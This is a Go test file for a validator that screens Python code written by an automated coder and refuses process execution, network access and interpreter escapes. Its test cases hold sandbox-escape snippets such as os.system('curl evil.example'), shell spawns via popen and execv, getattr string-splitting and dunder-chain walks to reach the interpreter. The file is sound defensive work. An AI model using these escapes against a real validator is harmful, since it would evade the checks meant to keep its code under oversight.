package ear

import (
	"os/exec"
	"strings"
	"testing"
)

func requirePython(t *testing.T) {
	t.Helper()
	if _, err := exec.LookPath("python3"); err != nil {
		t.Fatal("python3 is required to validate self-authored code; it must be present for this floor to be tested")
	}
}

// Everything here passed the original floor, which only refused the four
// dynamic-execution builtins called by bare name. Each is a way for authored
// code to run a process, reach the network, or walk back to the interpreter.
func TestValidateRefusesTheEscapesAroundBareNameChecks(t *testing.T) {
	requirePython(t)
	cases := []struct{ name, source, want string }{
		{"os.system", "import os\nos.system('curl evil.example')\n", "os.system"},
		{"os.popen", "import os\nos.popen('sh')\n", "os.popen"},
		{"os.execv", "import os\nos.execv('/bin/sh', ['sh'])\n", "os.execv"},
		{"os.fork", "import os\nos.fork()\n", "os.fork"},
		{"subprocess", "import subprocess\nsubprocess.run(['sh'])\n", "subprocess"},
		{"importlib", "import importlib\nm = importlib.import_module('os')\n", "importlib"},
		{"from-import", "from subprocess import run\nrun(['sh'])\n", "subprocess"},
		{"socket", "import socket\ns = socket.socket()\n", "socket"},
		{"urllib", "import urllib.request\n", "urllib"},
		{"pickle", "import pickle\npickle.loads(b'')\n", "pickle"},
		{"ctypes", "import ctypes\n", "ctypes"},
		{"builtins", "import builtins\n", "builtins"},
		{"getattr indirection", "import os\nf = getattr(os, 'sy' + 'stem')\nf('sh')\n", "getattr"},
		{"globals", "g = globals()\n", "globals"},
		{"dunder chain", "x = ().__class__.__bases__\n", "__bases__"},
		{"subclasses walk", "x = object.__subclasses__()\n", "__subclasses__"},
		{"code globals", "def f():\n    pass\nx = f.__globals__\n", "__globals__"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			ok, reason := (Coder{}).Validate(CodeCapability{Name: "c", Source: c.source})
			if ok {
				t.Fatalf("the floor admitted %s:\n%s", c.name, c.source)
			}
			if !strings.Contains(reason, c.want) {
				t.Errorf("reason = %q, want it to name %q", reason, c.want)
			}
		})
	}
}

// The originals must stay refused.
func TestValidateStillRefusesDynamicExecutionBuiltins(t *testing.T) {
	requirePython(t)
	for _, source := range []string{
		"exec('x=1')\n", "eval('1+1')\n", "compile('x=1', '<s>', 'exec')\n", "__import__('os')\n",
	} {
		if ok, _ := (Coder{}).Validate(CodeCapability{Name: "c", Source: source}); ok {
			t.Errorf("the floor admitted %q", strings.TrimSpace(source))
		}
	}
}

// A plain capability -- the kind the coder is actually for -- must still pass.
// A floor that refuses honest work would just push authors around it.
func TestValidateAdmitsAnOrdinaryCapability(t *testing.T) {
	requirePython(t)
	source := `import json
import os
import sys


def grade(score, dti):
    if score >= 740 and dti <= 0.3:
        return "A"
    if score >= 680:
        return "B"
    return "C"


payload = json.loads(sys.stdin.read())
result = {"grade": grade(payload["credit_score"], payload["debt_to_income"])}
with open(os.path.join("outputs", "grade.json"), "w") as handle:
    json.dump(result, handle)
print(json.dumps(result))
`
	ok, reason := (Coder{}).Validate(CodeCapability{Name: "risk_grade", Source: source})
	if !ok {
		t.Fatalf("an ordinary stdlib capability must pass the floor, refused with: %s", reason)
	}
}

// A floor that cannot run is not a floor. With no validator available the
// capability must be refused, never admitted unchecked.
func TestValidateRefusesEmptySource(t *testing.T) {
	if ok, reason := (Coder{}).Validate(CodeCapability{Name: "c", Source: "   \n"}); ok {
		t.Errorf("empty source must be refused, got ok (%s)", reason)
	}
}
